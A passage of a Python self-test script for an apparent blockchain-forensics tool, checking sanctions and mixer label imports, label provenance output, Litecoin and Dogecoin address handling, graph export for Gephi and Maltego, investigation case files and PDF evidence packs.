bulk31.DB_PATH = dir44 / "bulk_labels.sqlite"
bulk31._reset()
# Tornado Cash pools (real addresses, delisted 2025-03-21): the 100 ETH pool is in
# known.json as mixer; GSPOOL44 stands for a pool known only to GraphSense (the
# 1 ETH pool was that until add-tornado-linking put it in known.json);
# GSPOOL44, WA44/EL44 and CUR44 are invented
POOL44, GSPOOL44 = "0xa160cdab225685da1d56aa342ad8841c3b53f291", "0x" + "47" * 20
WA44, EL44, CUR44 = "0x" + "44" * 20, "0x" + "46" * 20, "0x" + "45" * 20
PACKS44 = {
    "aidecisions_ofac.yaml": f"""title: OFAC SDN crypto addresses (fixture, 2022 copy)
creator: selftest
confidence: authority_data
category: sanction
currency: ETH
lastmod: '2022-08-08'
source: https://home.treasury.gov/news/press-releases/jy0916
tags:
- address: '{POOL44}'
  label: TORNADO CASH
- address: '{GSPOOL44}'
  label: TORNADO CASH
- address: '{CUR44}'
  label: FIXTURE CURRENT ENTITY
""",
    "tornado_cash.yaml": f"""title: Tornado Cash pools (fixture)
creator: selftest
confidence: authority_data
category: mixing_service
currency: ETH
lastmod: '2022-08-08'
source: https://home.treasury.gov/news/press-releases/jy0916
tags:
- address: '{GSPOOL44}'
  label: Tornado Cash 1 ETH
""",
}
CSV44 = f"""address,network,entity,label,category,source,source_url,confidence,last_updated
{WA44},ethereum,Tornado Cash,OFAC Blocked: Fixture Pool,sanctioned,etherscan-labels,https://github.com/brianleect/etherscan-labels,medium,2026-10-01
{WA44},ethereum,Tornado Cash,Tornado.Cash: Fixture Pool,mixer,etherscan-labels,https://github.com/brianleect/etherscan-labels,medium,2026-10-01
"""
EL44CSV = f"""address,chainId,label,nameTag
"{EL44}",1,"ofac-sanctions-lists","Tornado.Cash: Fixture"
"{EL44}",1,"tornado-cash","Tornado.Cash: Fixture"
"""
DOWN44 = labels.requests.ConnectionError("down")
answers44 = {labels.ofac_url(t): DOWN44 for t in labels.OFAC_TICKERS}
answers44.update({labels.SOURCES[0]["url"]: "[]", TP_URL: zip40_of(PACKS44), EL_URL: EL44CSV,
                  WA_URL: gzip42.compress(CSV44.encode()),
                  RW_URL: labels.requests.ConnectionError("not in this section"), POOLS_URL: labels.requests.ConnectionError("not in this section")})
answers44.setdefault(POOLS_URL, labels.requests.ConnectionError("not in this section"))
labels.requests.get = lambda url, timeout=30: (
    (_ for _ in ()).throw(answers44[url]) if isinstance(answers44.get(url), Exception) else Resp40(answers44[url]))
try:
    gs44 = labels._yaml() is not None
    labels.update(etherscan_derived=True)                       # OFAC unreachable: no official list yet
    labels._KNOWN.clear()
    check("without the official list, an old sanctions tag says the list is missing",
          any("has not been downloaded" in n for n in bulk31.sanctions_notes(WA44))
          and labels.type_of(WA44) == "mixer", str(bulk31.sanctions_notes(WA44)))
    answers44.update({labels.ofac_url(t): "" for t in labels.OFAC_TICKERS})
    answers44[labels.ofac_url("ETH")] = CUR44 + "\n"
    labels.update(etherscan_derived=True)
    labels._KNOWN.clear()
    ev44 = None
    from chainrecon.labels import audit as audit44
    if gs44:
        ev44 = audit44.evidence(POOL44)
        check("a GraphSense OFAC tag on a delisted Tornado pool leaves it mixer (known.json)",
              labels.type_of(POOL44) == "mixer" and ev44["type"] == "mixer", str(ev44))
        check("`labels why` says the pool was listed per GraphSense but is not on the current list",
              any("listed by OFAC per graphsense-tagpacks, 2022-08-08" in n
                  and "not on the current list" in n and "TORNADO CASH" in n
                  for n in ev44["sanctions"]), str(ev44["sanctions"]))
        why44 = " ".join(CliRunner().invoke(cli39.app, ["labels", "why", POOL44]).output.split())
        check("the CLI prints the note", "not on the current list" in why44
              and "graphsense-tagpacks" in why44, why44)
        gsrow44 = next(r for r in bulk31.imported_rows(GSPOOL44))
        check("a pool known only to GraphSense keeps its mixer tag, not the sanctions tag",
              labels.type_of(GSPOOL44) == "mixer" and gsrow44["category"] == "mixing_service"
              and "TORNADO CASH" in (gsrow44["sanction"] or ""), str(gsrow44))
        cur44 = labels.lookup(CUR44)
        check("an address on the current list is sanctioned, named, and has no note",
              cur44["type"] == "sanctioned"
              and cur44["name"] == "OFAC SDN (sanctioned): FIXTURE CURRENT ENTITY"
              and bulk31.sanctions_notes(CUR44) == [], str(cur44))
    else:
        check("PyYAML missing: GraphSense part of section 44 skipped", True)
    wa44 = audit44.evidence(WA44)
    check("a wallet-attribution 'sanctioned' row on a pool: mixer row shown, note from the claim",
          wa44["type"] == "mixer" and any("per wallet-attribution, 2026-10-01" in n
                                          and "not on the current list" in n for n in wa44["sanctions"]),
          str(wa44))
    el44 = audit44.evidence(EL44)
    check("an eth-labels OFAC slug gives the same note, dated by download",
          el44["type"] == "mixer" and any("listed by OFAC per eth-labels, downloaded" in n
                                          for n in el44["sanctions"]), str(el44))
    check("a sanctions tag never sets risk: the pool scores as a mixer, not 100",
          labels.risk_score(WA44) == labels.RISK["mixer"] < 100)
    # a database written before task 2.8 (no `sanction` column) is upgraded on open
    old44 = dir44 / "old.sqlite"
    c44 = sqlite44.connect(old44)
    c44.execute("CREATE TABLE imported (key TEXT NOT NULL, dataset TEXT NOT NULL, chain TEXT, "
                "name TEXT, type TEXT, category TEXT, upstream TEXT, licence TEXT, imported_at TEXT, "
                "lastmod TEXT, confidence TEXT, strength INTEGER, kind TEXT, actor TEXT, "
                "PRIMARY KEY (key, dataset)) WITHOUT ROWID")
    c44.execute("CREATE TABLE datasets (dataset TEXT PRIMARY KEY, title TEXT, source TEXT, "
                "source_kind TEXT, url TEXT, licence TEXT, count INTEGER, imported_at TEXT)")
    c44.execute("INSERT INTO imported VALUES (?,?,?,?,?,?,?,?,?,?,?,?,?,?)",
                (WA44, "old", "eth", "Old row", "scam", "", "", "", "2026-01-01", "", "", 1,
                 "attribution", ""))
    c44.commit()
    c44.close()
    bulk31.DB_PATH = old44
    bulk31._reset()
    old_rows44 = bulk31.imported_rows(WA44)
    check("an older database gains the sanction column and still answers",
          len(old_rows44) == 1 and old_rows44[0]["sanction"] is None
          and bulk31.sanctions_notes(WA44) == [], str(old_rows44))
finally:
    labels.requests.get, labels._IMPORTED, bulk31.DB_PATH = real_get44, real_imported44, real_db44
    bulk31._reset()
    labels._KNOWN.clear()


# ---------------------------------------------------------------- update-labels report
section("45. update-labels: count, skipped, licence or error per list; failures keep the old copy")
dir45 = Path(tempfile.mkdtemp())
real_get45, real_imported45, real_db45 = labels.requests.get, labels._IMPORTED, bulk31.DB_PATH
labels._IMPORTED = dir45 / "imported_labels.json"
bulk31.DB_PATH = dir45 / "bulk_labels.sqlite"
bulk31._reset()
SS45, OFAC45 = labels.SOURCES[0], next(s for s in labels.SOURCES if s["format"] == "ofac-tickers")
PH45, SANC45 = "0x" + "45" * 20, "0x" + "4a" * 20          # invented
DOWN45 = labels.requests.ConnectionError("down")
answers45 = {labels.ofac_url(t): "" for t in labels.OFAC_TICKERS}
answers45.update({SS45["url"]: json.dumps([PH45, PH45.upper().replace("0X", "0x"), "0x123", ""]),
                  labels.ofac_url("ETH"): SANC45 + "\n",
                  TP_URL: DOWN45, EL_URL: DOWN45, WA_URL: DOWN45, RW_URL: DOWN45, POOLS_URL: DOWN45})
answers45.setdefault(POOLS_URL, labels.requests.ConnectionError("not in this section"))
labels.requests.get = lambda url, timeout=30: (
    (_ for _ in ()).throw(answers45[url]) if isinstance(answers45.get(url), Exception) else Resp40(answers45[url]))
try:
    res45 = {n: (c, e, note) for n, c, e, note in labels.update()}
    ss45, of45, wa45 = res45[SS45["name"]], res45[OFAC45["name"]], res45[next(
        s for s in labels.SOURCES if s["url"] == WA_URL)["name"]]
    check("a stored list reports its count and licence; an invalid entry is counted as skipped",
          ss45[0] == 1 and ss45[1] is None and ss45[2].startswith(f"licence: {SS45['licence']}")
          and "skipped 1 that are not valid addresses" in ss45[2], str(ss45))
    check("every stored list names its licence",
          all(note.startswith(f"licence: {s['licence']}") for s in labels.SOURCES
              for c, e, note in [res45[s["name"]]] if e is None and c is not None), str(res45))
    check("a first download that fails says there is no previous copy",
          wa45[0] == 0 and "down" in wa45[1] and "no previous copy to keep" in wa45[1], str(wa45))
    today45 = __import__("datetime").date.today().isoformat()
    answers45[SS45["url"]] = "[]"
    answers45[labels.ofac_url("ETH")] = DOWN45
    res45b = {n: (c, e) for n, c, e, _ in labels.update()}
    labels._KNOWN.clear()
    check("an empty list keeps the previous copy and says how big and how old it is",
          res45b[SS45["name"]][1] == f"the list came back empty; kept the previous copy "
                                     f"(1 addresses, imported {today45})"
          and labels.type_of(PH45) == "scam", str(res45b[SS45["name"]]))
    check("a failed OFAC download keeps the previous sanctions list",
          "kept the previous copy (1 addresses" in (res45b[OFAC45["name"]][1] or "")
          and labels.type_of(SANC45) == "sanctioned", str(res45b[OFAC45["name"]]))
    answers45[SS45["url"]] = "{not json"
    bad45 = {n: e for n, _, e, _ in labels.update()}[SS45["name"]]
    check("a broken download keeps the previous copy", "kept the previous copy" in (bad45 or "")
          and labels.type_of(PH45) == "scam", str(bad45))
    answers45[SS45["url"]] = json.dumps([PH45, "0x123"])
    run45 = " ".join(CliRunner().invoke(cli39.app, ["update-labels"]).output.split())
    check("update-labels prints count, licence and skipped count, or the error and what was kept",
          "1 addresses" in run45 and f"licence: {SS45['licence']}" in run45
          and "skipped 1 that are not valid addresses" in run45
          and "kept the previous copy (1 addresses" in run45
          and "no previous copy to keep" in run45, run45)
finally:
    labels.requests.get, labels._IMPORTED, bulk31.DB_PATH = real_get45, real_imported45, real_db45
    bulk31._reset()
    labels._KNOWN.clear()


# ---------------------------------------------------------------- labels why: every source
section("46. labels why: every source that knows an address, with its provenance")
dir46 = Path(tempfile.mkdtemp())
real_imported46, real_db46 = labels._IMPORTED, bulk31.DB_PATH
labels._IMPORTED = dir46 / "imported_labels.json"
bulk31.DB_PATH = dir46 / "bulk_labels.sqlite"
bulk31._reset()
BOTH46, HEUR46, KN46 = "0x" + "46" * 20, "0x" + "47" * 20, "0x" + "48" * 20     # invented
FIX46 = {"graphsense-tagpacks": ("GraphSense TagPacks", "research", "MIT", [
             {"key": BOTH46, "name": "Fixture Exchange <b>", "type": "exchange", "category": "exchange",
              "upstream": "https://example.org/proof", "lastmod": "2025-01-02",
              "confidence": "service_data", "strength": 2, "kind": "attribution", "actor": "fixture_ex"},
             {"key": HEUR46, "name": "CoinJoin output", "type": "mixer", "category": "coinjoin",
              "upstream": "", "lastmod": "", "confidence": "heuristic", "strength": 0,
              "kind": "heuristic", "actor": ""}]),
         "eth-labels": ("eth-labels", "explorer-tag", "MIT", [
             {"key": BOTH46, "name": "Fixture Ex 3", "type": "exchange", "category": "exchange",
              "upstream": "", "lastmod": "", "confidence": "", "strength": 1,
              "kind": "attribution", "actor": ""},
             {"key": KN46, "name": "Fixture tag", "type": "scam", "category": "phish-hack",
              "upstream": "", "lastmod": "", "confidence": "", "strength": 1,
              "kind": "attribution", "actor": ""}])}
try:
    for ds46, (title46, sk46, lic46, rows46) in FIX46.items():
        bulk31.replace_dataset(
            {"dataset": ds46, "title": title46, "source": f"{title46} fixture", "source_kind": sk46,
             "url": "", "licence": lic46, "imported_at": "2026-11-16"},
            [dict(r, chain="eth", licence=lic46, imported_at="2026-11-16") for r in rows46])
    labels._KNOWN.clear()
    labels._load()
    from chainrecon.labels import audit as audit46
    ev46 = audit46.evidence(BOTH46)
    src46 = {r["dataset"]: r for r in ev46["sources"]}
    check("an address known to GraphSense and eth-labels lists both sources",
          set(src46) == {"graphsense-tagpacks", "eth-labels"}, str(ev46["sources"]))
    gs46, el46 = src46.get("graphsense-tagpacks", {}), src46.get("eth-labels", {})
    check("each source carries dataset, upstream, licence, dates, confidence, strength and kind",
          (gs46.get("upstream"), gs46.get("licence"), gs46.get("imported_at"), gs46.get("lastmod"),
           gs46.get("confidence"), gs46.get("strength"), gs46.get("kind"))
          == ("https://example.org/proof", "MIT", "2026-11-16", "2025-01-02", "service_data", 2,
              "attribution"), str(gs46))
    check("the stronger source is marked as the one shown; the other is listed, not shown",
          gs46.get("shown") and not el46.get("shown") and ev46["name"] == "Fixture Exchange <b>",
          str(ev46["sources"]))
    why46 = " ".join(CliRunner().invoke(cli39.app, ["labels", "why", BOTH46]).output.split())
    check("the CLI prints both sources with their provenance",
          "graphsense-tagpacks" in why46 and "eth-labels" in why46
          and "https://example.org/proof" in why46 and "licence : MIT" in why46
          and "service_data → strength 2/3, attribution" in why46
          and "upstream date 2025-01-02" in why46
          # the actor line became the entity line (add-entity-model 2.1)
          and "entity : fixture_ex (fixture_ex), actor tag" in why46, why46)
    check("a dataset without an upstream says 'no upstream source cited'; strength 1 is weak",
          "no upstream source cited" in why46 and "strength 1/3, attribution, explorer-tag weak" in why46,
          why46)
    check("imported text is printed literally, not as markup", "Fixture Exchange <b>" in why46, why46)
    hev46 = audit46.evidence(HEUR46)
    hwhy46 = " ".join(CliRunner().invoke(cli39.app, ["labels", "why", HEUR46]).output.split())
    check("a heuristic row is listed as heuristic, never as the label",
          not hev46["known"] and [r["kind"] for r in hev46["sources"]] == ["heuristic"]
          and not hev46["sources"][0]["shown"]
          and "No label" in hwhy46 and "heuristic — not a label" in hwhy46, hwhy46)
    labels._KNOWN.clear()
    labels._load()            # evidence() reads the curated entry the label layer loaded
    labels._KNOWN[KN46.lower()] = {
        "name": "Curated", "type": "exchange", "source": "known.json fixture",
        "source_kind": "research", "added": "2026-01-01"}
    kev46 = audit46.evidence(KN46)
    check("a curated label is shown and the imported tag on the same address is still listed",
          [(r["dataset"], r["shown"]) for r in kev46["sources"]]
          == [("known.json", True), ("eth-labels", False)], str(kev46["sources"]))
finally:
    labels._IMPORTED, bulk31.DB_PATH = real_imported46, real_db46
    bulk31._reset()
    labels._KNOWN.clear()


# ---------------------------------------------------------------- Etherscan-derived: opt-in
section("47. Etherscan-derived labels only with update-labels --etherscan-derived")
dir47 = Path(tempfile.mkdtemp())
real_get47, real_imported47, real_db47 = labels.requests.get, labels._IMPORTED, bulk31.DB_PATH
labels._IMPORTED = dir47 / "imported_labels.json"
bulk31.DB_PATH = dir47 / "bulk_labels.sqlite"
bulk31._reset()
EL47, WAES47, WADL47, GSES47, GSCLOUD47, GSHACK47 = ("0x" + c * 40 for c in "abcdef")  # invented
PACKS47 = {
    "etherscan-wordcloud-exchange.yaml": f"""title: Etherscan exchange
creator: selftest
category: exchange
source: https://etherscan.io/accounts/label/exchange
confidence: web_crawl
currency: ETH
tags:
- address: '{GSES47}'
  label: Copied Exchange
""",
    "fixture_hacks.yaml": f"""title: Hacks (fixture)
creator: selftest
category: exchange
confidence: forensic
currency: ETH
lastmod: '2025-01-01'
tags:
- address: '{GSCLOUD47}'
  label: Cloud Exchange
  source: https://bscscan.com/accounts/label/exchange
- address: '{GSHACK47}'
  label: Fixture Exploiter
  abuse: service_hack
  source: https://etherscan.io/tx/0x1234
""",
}
EL47CSV = f"""address,chainId,label,nameTag
"{EL47}",1,"phish-hack","Fake_Phishing47"
"""
WA47 = f"""address,network,entity,label,category,source,source_url,confidence,last_updated
{WAES47},ethereum,Fixture,Fixture Hacker,hack,etherscan-labels,https://github.com/brianleect/etherscan-labels,medium,2026-10-01
{WADL47},ethereum,Fixture CEX,Fixture CEX hot wallet,exchange,defillama-cex,https://defillama.com/cexs,high,2026-10-01
"""
answers47 = {labels.ofac_url(t): "" for t in labels.OFAC_TICKERS}
answers47.update({labels.SOURCES[0]["url"]: "[]", TP_URL: zip40_of(PACKS47), EL_URL: EL47CSV,
                  WA_URL: gzip42.compress(WA47.encode()),
                  RW_URL: labels.requests.ConnectionError("not in this section"), POOLS_URL: labels.requests.ConnectionError("not in this section")})
asked47 = []
def get47(url, timeout=30):
    asked47.append(url)
    a = answers47[url]
    if isinstance(a, Exception):
        raise a
    return Resp40(a)
labels.requests.get = get47
try:
    EL47SRC = next(s for s in labels.SOURCES if s["url"] == EL_URL)
    WA47SRC = next(s for s in labels.SOURCES if s["url"] == WA_URL)
    TP47SRC = next(s for s in labels.SOURCES if s["url"] == TP_URL)
    on47 = {n: (c, e, note) for n, c, e, note in labels.update(etherscan_derived=True)}
    labels._KNOWN.clear()
    check("with --etherscan-derived, eth-labels and wallet-attribution's etherscan-labels rows are imported",
          on47[EL47SRC["name"]][0] == 1 and labels.type_of(EL47) == "scam"
          and labels.type_of(WAES47) == "scam", str(on47[EL47SRC["name"]]))
    asked47.clear()
    off47 = {n: (c, e, note) for n, c, e, note in labels.update()}
    labels._KNOWN.clear()
    el47 = off47[EL47SRC["name"]]
    check("by default eth-labels is not downloaded and the copy stored earlier is removed",
          el47[0] is None and el47[1] is None and EL_URL not in asked47
          and "--etherscan-derived" in el47[2]
          and "removed the copy stored earlier (1 addresses)" in el47[2]
          and labels.type_of(EL47) == "unknown" and not bulk31.imported_rows(EL47), str(el47))
    wa47 = off47[WA47SRC["name"]]
    check("by default wallet-attribution skips etherscan-labels rows and keeps the others",
          wa47[0] == 1 and "skipped 1 rows copied from Etherscan label pages" in wa47[2]
          and labels.type_of(WAES47) == "unknown" and labels.type_of(WADL47) == "exchange", str(wa47))
    if labels._yaml() is not None:
        tp47 = off47[TP47SRC["name"]]
        check("by default GraphSense skips etherscan-* packs and tags citing a label cloud",
              "skipped 2 tags copied from Etherscan label clouds" in tp47[2]
              and not bulk31.imported_rows(GSES47) and not bulk31.imported_rows(GSCLOUD47), str(tp47))
        check("a GraphSense tag citing an Etherscan transaction page is not a copied label",
              labels.type_of(GSHACK47) == "scam", labels.type_of(GSHACK47))
    else:
        check("PyYAML missing: GraphSense part of section 47 skipped", True)
    run47 = " ".join(CliRunner().invoke(cli39.app, ["update-labels"]).output.split())
    check("update-labels without the flag shows eth-labels as not downloaded, how to include it",
          f"– {EL47SRC['name']} not downloaded: Etherscan-derived; run update-labels "
          "--etherscan-derived to include it" in run47 and "Etherscan's terms" not in run47, run47)
    run47b = " ".join(CliRunner().invoke(cli39.app, ["update-labels", "--etherscan-derived"]).output.split())
    check("with the flag, update-labels quotes Etherscan's terms before importing",
          "Including Etherscan-derived labels." in run47b and "etherscan.io/terms" in run47b
          and "do not redistribute them" in run47b and "1 addresses" in run47b, run47b)
finally:
    labels.requests.get, labels._IMPORTED, bulk31.DB_PATH = real_get47, real_imported47, real_db47
    bulk31._reset()
    labels._KNOWN.clear()


# ---------------------------------------------------------------- Litecoin, Dogecoin
section("33. Litecoin and Dogecoin; outputs and change on UTXO chains")
LTC_L, LTC_M = "LXTras9zXwkUvmsAF15hUu86by2UdNLSWk", "MQSs17ECe51kqhkFPQY98wiyPvGuK5iCB6"   # Binance PoR
LTC_B32, DOGE_D = "ltc1q32lyrhp9zpww22phqjwwmelta0c8a5q9pnjng2", "DGmzv39riELTuigZCUD6sWoHEHPdSbxdUB"
check("Litecoin L…, M… and ltc1… addresses validate, with their checksums",
      all(addresses.validate(a, "ltc")[0] for a in (LTC_L, LTC_M, LTC_B32)))
check("a Dogecoin D… address validates", addresses.validate(DOGE_D, "doge")[0])
check("an address of one UTXO chain is refused on another",
      not addresses.validate(LTC_L, "doge")[0] and not addresses.validate(DOGE_D, "ltc")[0]
      and not addresses.validate(LTC_L, "btc")[0])
check("Litecoin and Dogecoin are supported chains, UTXO, with no tokens",
      chains.is_utxo("ltc") and chains.is_utxo("doge") and chains.symbol("doge") == "DOGE"
      and chains.token_holdings(DOGE_D, "doge") == [])
bc33 = bitcoin._from_blockcypher({
    "hash": "dtx", "confirmed": "2026-04-20T09:27:00Z",
    "inputs": [{"addresses": ["DSenderSenderSenderSenderSender11"], "output_value": 300_000_000}],
    "outputs": [{"addresses": ["DReceiverReceiverReceiverReceive1"], "value": 250_000_000},
                {"addresses": None, "value": 0}]})
check("a BlockCypher transaction is read into the same shape as Esplora's",
      bc33["vin"][0]["prevout"] == {"scriptpubkey_address": "DSenderSenderSenderSenderSender11", "value": 300_000_000}
      and bc33["vout"][0]["value"] == 250_000_000 and bc33["status"]["block_time"] == 1776677220)
ME33, OTHER33, TO33 = "LMeMeMeMeMeMeMeMeMeMeMeMeMeMeMe11", "LOtherOtherOtherOtherOtherOther11", "LToToToToToToToToToToToToToToTo11"
SAT = bitcoin.SATS
txs33 = [{"txid": "split", "status": {"block_time": 100},
          # ME and OTHER fund it half each; three equal outputs to one recipient, change to ME
          "vin": [{"prevout": {"scriptpubkey_address": ME33, "value": 5 * SAT}},
                  {"prevout": {"scriptpubkey_address": OTHER33, "value": 5 * SAT}}],
          "vout": [{"scriptpubkey_address": TO33, "value": 3 * SAT}] * 3
                  + [{"scriptpubkey_address": ME33, "value": 1 * SAT - 1000}]}]
saved33 = {n: getattr(bitcoin, n) for n in ("transfers", "change", "raw_txs")}
bitcoin.transfers, bitcoin.change = REAL_UTXO["transfers"], REAL_UTXO["change"]
bitcoin.raw_txs = lambda address, max_txs=500, chain="btc": txs33
saved_store33 = chains.USE_STORE
try:
    rows33 = bitcoin.transfers(ME33, 100, chain="ltc")
    check("equal outputs to one recipient in one transaction are one row, summed",
          len(rows33) == 1 and abs(rows33[0]["value"] - 4.5) < 1e-9 and rows33[0]["symbol"] == "LTC", str(rows33))
    chains.USE_STORE = True
    store.save("ltc", ME33, rows33)
    back33 = [r for r in store.load(chain="ltc", address=ME33, native_symbol="LTC") if r["hash"] == "split"]
    check("and the store keeps all of it", len(back33) == 1 and abs(back33[0]["value"] - 4.5) < 1e-9, str(back33))
    ch33 = bitcoin.change(ME33, 100, chain="ltc")
    check("change counts in full as received, in the address's share of the inputs as sent",
          abs(ch33["received"] - (1 - 1e-5)) < 1e-9 and abs(ch33["sent"] - (1 - 1e-5) / 2) < 1e-9, str(ch33))
finally:
    for n, f in saved33.items():
        setattr(bitcoin, n, f)
    chains.USE_STORE = saved_store33

# ---------------------------------------------------------------- graph export
section("34. graph export: GraphML for Gephi, CSV for Maltego")
from chainrecon import export as export34
import csv
import io
import xml.etree.ElementTree as ET34
G34 = {"symbol": "ETH", "direction": "out",
       "nodes": [{"id": "0x" + "a1" * 20, "short": "0xa1…", "type": "unknown", "label": "", "root": True,
                  "terminal": False, "level": 0},
                 {"id": "0x" + "b2" * 20, "short": "0xb2…", "type": "exchange", "label": "Some & <Exchange>",
                  "root": False, "terminal": True, "level": 1}],
       "edges": [{"from": "0x" + "a1" * 20, "to": "0x" + "b2" * 20, "value": 1.5, "tx": 2, "usd": 4500.0,
                  "memo": "12345"}]}
gml34 = export34.render(G34, "eth", "graphml")
root34 = ET34.fromstring(gml34)
NS34 = {"g": "http://graphml.graphdrawing.org/xmlns"}
nodes34 = root34.findall(".//g:node", NS34)
edge34 = root34.find(".//g:edge", NS34)
data34 = {d.get("key"): d.text for d in edge34.findall("g:data", NS34)}
check("GraphML is well-formed, directed, with every node and edge",
      len(nodes34) == 2 and root34.find("g:graph", NS34).get("edgedefault") == "directed"
      and edge34.get("source") == "0x" + "a1" * 20, gml34[:200])
check("edges keep amount, USD, transfer count and the exchange memo",
      data34 == {"e_amount": "1.5", "e_symbol": "ETH", "e_usd": "4500.0", "e_transfers": "2", "e_memo": "12345",
                 "e_weight": "1.51"},
      str(data34))
nd34 = {n.get("id"): {d.get("key"): d.text for d in n.findall("g:data", NS34)} for n in nodes34}
rn34, ex34 = nd34["0x" + "a1" * 20], nd34["0x" + "b2" * 20]
check("Gephi gets a layout and the web UI's look: one column per hop, colour by kind, root largest",
      (rn34["n_x"], ex34["n_x"]) == ("0.0", "360.0")
      and (ex34["n_r"], ex34["n_g"], ex34["n_b"]) == ("63", "223", "135")
      and float(rn34["n_size"]) > float(ex34["n_size"]), f"{rn34} {ex34}")
gx34 = ET34.fromstring(export34.render(G34, "eth", "gexf"))
GX34 = {"g": "http://www.gexf.net/1.2draft", "viz": "http://www.gexf.net/1.2draft/viz"}
gnodes34 = {n.get("id"): n for n in gx34.findall(".//g:node", GX34)}
gex34 = gnodes34["0x" + "b2" * 20]
check("GEXF for Gephi: every node carries its position, size and colour in viz:, edges their thickness",
      all(n.find("viz:position", GX34) is not None and n.find("viz:size", GX34) is not None
          and n.find("viz:color", GX34) is not None for n in gnodes34.values())
      and gex34.get("label") == "Some & <Exchange>"
      and gex34.find("viz:color", GX34).get("g") == "223" and gex34.find("viz:position", GX34).get("x") == "360.0"
      and gx34.find(".//g:edge/viz:thickness", GX34).get("value") == "1.51")
pos34 = export34.layout({**G34, "direction": "in"})
check("traced backwards, the columns are mirrored so the money still flows left to right",
      pos34["0x" + "b2" * 20][0] == -360.0 and pos34["0x" + "a1" * 20][0] == 0.0, str(pos34))
check("labels with markup characters are escaped, not broken",
      any(d.text == "Some & <Exchange>" for d in root34.iter("{http://graphml.graphdrawing.org/xmlns}data")))
csv34 = list(csv.reader(io.StringIO(export34.render(G34, "eth", "csv"))))
check("CSV: one row per edge, both ends labelled, explorer links included",
      csv34[0][:6] == ["from", "from_label", "from_kind", "to", "to_label", "to_kind"] and len(csv34) == 2
      and csv34[1][4] == "Some & <Exchange>" and csv34[1][5] == "exchange"
      and csv34[1][csv34[0].index("to_explorer")].startswith("https://etherscan.io/address/"), str(csv34))
try:
    export34.render(G34, "eth", "pdf")
    fmt34 = "accepted"
except ValueError:
    fmt34 = "refused"
check("an unknown format is refused", fmt34 == "refused")

# ---------------------------------------------------------------- cases
section("35. cases: an investigation kept as a file")
from chainrecon import case as case35
SUS35, EX35 = "0x" + "5a" * 20, "0x" + "e7" * 20
p35 = case35.new("selftest-case", note="opened by selftest")
check("a new case is a file in the cases folder", p35.exists() and p35.parent == case35.CASES_DIR)
try:
    case35.new("selftest-case")
    dup35 = "allowed"
except case35.CaseError:
    dup35 = "refused"
check("a case name cannot be taken twice", dup35 == "refused")
case35.add("selftest-case", SUS35, "eth", "suspect", "the thief")
case35.add("selftest-case", EX35, "eth", "exchange")
case35.add("selftest-case", SUS35.upper().replace("0X", "0x"), "eth", "suspect", "the thief, again")
c35 = case35.load("selftest-case")
check("adding an address again updates it instead of duplicating it",
      len(c35["addresses"]) == 2 and c35["addresses"][0]["note"] == "the thief, again")
for bad35 in [("selftest-case", "not-an-address", "eth", "suspect"), ("selftest-case", EX35, "eth", "boss")]:
    try:
        case35.add(*bad35)
        r35 = "accepted"
    except case35.CaseError:
        r35 = "refused"
    check(f"refused: {bad35[1][:14]} as {bad35[3]}", r35 == "refused")
case35.note("selftest-case", "asked the exchange to freeze")
snaps35 = {SUS35: {"at": 1, "balance": 10.0, "last_seen": 100, "error": None},
           EX35: {"at": 1, "balance": 5.0, "last_seen": 200, "error": None}}
rep35 = case35.refresh("selftest-case", take=lambda a, c: dict(snaps35[a]))
check("the first refresh takes a snapshot of each address",
      [r["changes"] for r in rep35] == [["first snapshot"], ["first snapshot"]] and not any(r["moved"] for r in rep35))
snaps35[SUS35] = {"at": 2, "balance": 2.5, "last_seen": 300, "error": None}
snaps35[EX35] = {"at": 2, "balance": None, "last_seen": None, "error": "rate limited"}
rep35 = {r["address"]: r for r in case35.refresh("selftest-case", take=lambda a, c: dict(snaps35[a]))}
check("the next refresh says the money moved: balance and new activity",
      rep35[SUS35]["moved"] and any("10.00000000 -> 2.50000000" in d for d in rep35[SUS35]["changes"])
      and any(d.startswith("new activity") for d in rep35[SUS35]["changes"]), str(rep35[SUS35]["changes"]))
c35 = case35.load("selftest-case")
check("an address that could not be read keeps its last good snapshot",
      not rep35[EX35]["moved"] and next(a for a in c35["addresses"] if a["address"] == EX35)["snapshot"]["balance"] == 5.0)
check("the case keeps its notes, and no half-written file is left behind",
      [n["text"] for n in c35["notes"]] == ["opened by selftest", "asked the exchange to freeze"]
      and not list(case35.CASES_DIR.glob("*.tmp")))
other35 = Path(tempfile.mkdtemp()) / "handed-over.json"
other35.write_text(json.dumps({k: v for k, v in c35.items() if not k.startswith("_")}), encoding="utf-8")
check("a case file handed over by path opens like any other",
      case35.load(str(other35))["name"] == "selftest-case")
other35.write_text("{\"not\": \"a case\"}", encoding="utf-8")
try:
    case35.load(str(other35))
    nc35 = "opened"
except case35.CaseError:
    nc35 = "refused"
check("a JSON file that is not a case is refused", nc35 == "refused")

# ---------------------------------------------------------------- evidence pack as PDF
section("36. evidence pack as PDF")
from chainrecon import evidence as ev36, pdf as pdf36
V36, T36, HOT36 = "0x" + "c1" * 20, "0x" + "c2" * 20, "0x" + "c3" * 20
doc36 = {"generated": "2026-11-08 12:00 UTC", "tool": "chainrecon selftest", "chain": "eth",
         "check": {"verdict": "drained", "address": V36, "to": T36, "to_label": "", "start": 1790000000,
                   "end": 1790000300, "transfers": 2, "assets": {"ETH": 1.5, "USDT": 900.0}, "nfts": 0,
                   "other_wallets_same_hour": 14, "resweeps": 1,
                   "drain_txs": [{"timestamp": 1790000000, "value": 1.5, "symbol": "ETH", "hash": "0x" + "d1" * 32},
                                 {"timestamp": 1790000300, "value": 900.0, "symbol": "USDT", "hash": "0x" + "d2" * 32}]},
         "deposits": [{"exchange": "KuCoin hot wallet", "exchange_address": HOT36, "memo": "1234567",
                       "value": 2.0, "symbol": "ETH", "last_ts": 1790003600, "hash": "0x" + "d3" * 32,
                       "company": "KuCoin", "portal": "https://www.kucoin.com/legal/requests", "via": [],
                       "from": T36}], "path": []}
try:
    pdf36.fonts()
    font36 = True
except pdf36.PdfError as e:
    font36 = str(e)
if font36 is True:
    for lang36 in ("en", "ru"):
        b36 = ev36.render_pdf(doc36, lang36)
        check(f"a {lang36.upper()} evidence pack renders as a PDF, with every transaction linked",
              b36[:5] == b"%PDF-" and b36.count(b"/URI") >= 3 and b"etherscan.io/tx/0x" + b"d1" * 32 in b36,
              f"{len(b36)} bytes, {b36.count(b'/URI')} links")
    out36 = Path(tempfile.mkdtemp())
    paths36 = ev36.write(dict(doc36), out36, "ru")
    check("the saved pack includes the PDF alongside HTML, Markdown and JSON",
          [p.suffix for p in paths36] == [".pdf", ".html", ".md", ".json"] and all(p.exists() for p in paths36))
else:
